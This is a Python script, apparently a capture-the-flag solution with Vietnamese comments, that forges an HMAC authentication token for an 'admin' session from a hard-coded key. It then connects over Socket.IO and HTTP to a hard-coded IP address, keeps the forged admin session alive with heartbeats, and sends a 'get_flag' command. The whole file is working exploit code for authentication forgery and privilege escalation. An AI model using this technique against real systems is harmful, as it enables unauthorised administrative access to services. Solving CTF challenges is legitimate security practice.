import socketio
import json
import hmac
import hashlib
import requests
import time
import threading

SERVER_URL = 'http://194.102.62.175:23165'
KEY = b"NobodyExpectsTheSpainishInquisit"

sio = socketio.Client()

def xor_crypt(data_bytes, key):
    res = bytearray()
    for i in range(len(data_bytes)):
        res.append(data_bytes[i] ^ key[i % len(key)])
    return res

def compute_auth_token(data_string):
    return hmac.new(KEY, data_string.encode(), hashlib.sha256).hexdigest()

admin_session = "admin"
admin_token = compute_auth_token(admin_session)

@sio.on('connect')
def on_connect():
    print("[+] Đã kết nối Socket.IO thành công!")
    # Gửi heartbeat đầu tiên với quyền admin
    payload = {"session_id": admin_session, "auth_token": admin_token}
    print("[*] Bắt đầu gửi Heartbeat với quyền Admin...")
    sio.emit('heartbeat', payload)

@sio.on('session_bundle')
def on_session_bundle(data):
    print("[+] Server vừa cấp cho bạn một Session rác (Bỏ qua vì mình dùng Admin)")

@sio.on('heartbeat_ack')
def on_hb_ack(*args):
    print("[+] Server trả lời: Heartbeat Acknowledged! (Admin session đang sống)")
    # Ngủ 5 giây rồi gửi lại heartbeat để nuôi session
    time.sleep(5)
    sio.emit('heartbeat', {"session_id": admin_session, "auth_token": admin_token})
    
    # Tiện tay gửi luôn lệnh lấy cờ
    sio.emit('message', {"command": "get_flag", "session_id": admin_session, "auth_token": admin_token})

@sio.on('message')
def on_message(data):
    print("\n" + "🔥"*20)
    print("🚩 CÓ TIN NHẮN TỪ SERVER (FLAG NẰM Ở ĐÂY CHĂNG?):")
    print(json.dumps(data, indent=4))
    print("🔥"*20 + "\n")

# Bắt tóm mọi event lạ khác (phòng khi server gửi flag qua tên event khác)
@sio.on('*')
def catch_all(event, data):
    if event not in ['heartbeat_ack', 'session_bundle', 'message']:
        print(f"\n[?] BẮT ĐƯỢC EVENT LẠ: '{event}' -> Dữ liệu: {data}")

if __name__ == '__main__':
    print("="*50)
    print(" CHIẾN DỊCH: TREO SOCKET RÌNH FLAG CỦA ADMIN")
    print("="*50)
    
    # Thử gọi 1 request HTTP (REST API) nhẹ xem server có giấu cờ ở trang chủ không
    try:
        r = requests.get(SERVER_URL, headers={"Authorization": f"Bearer {admin_token}", "Cookie": f"session_id=admin; auth_token={admin_token}"})
        if r.status_code == 200 and len(r.text) > 0:
            print("[+] Phản hồi từ HTTP GET /:", r.text[:200])
    except:
        pass

    try:
        # Treo kết nối Socket.io mãi mãi
        sio.connect(SERVER_URL, transports=['polling'])
        print("[*] Đang treo kết nối... Hãy kiên nhẫn chờ vài phút nhé!\n")
        sio.wait()
    except Exception as e:
        print("[-] Lỗi Socket:", e)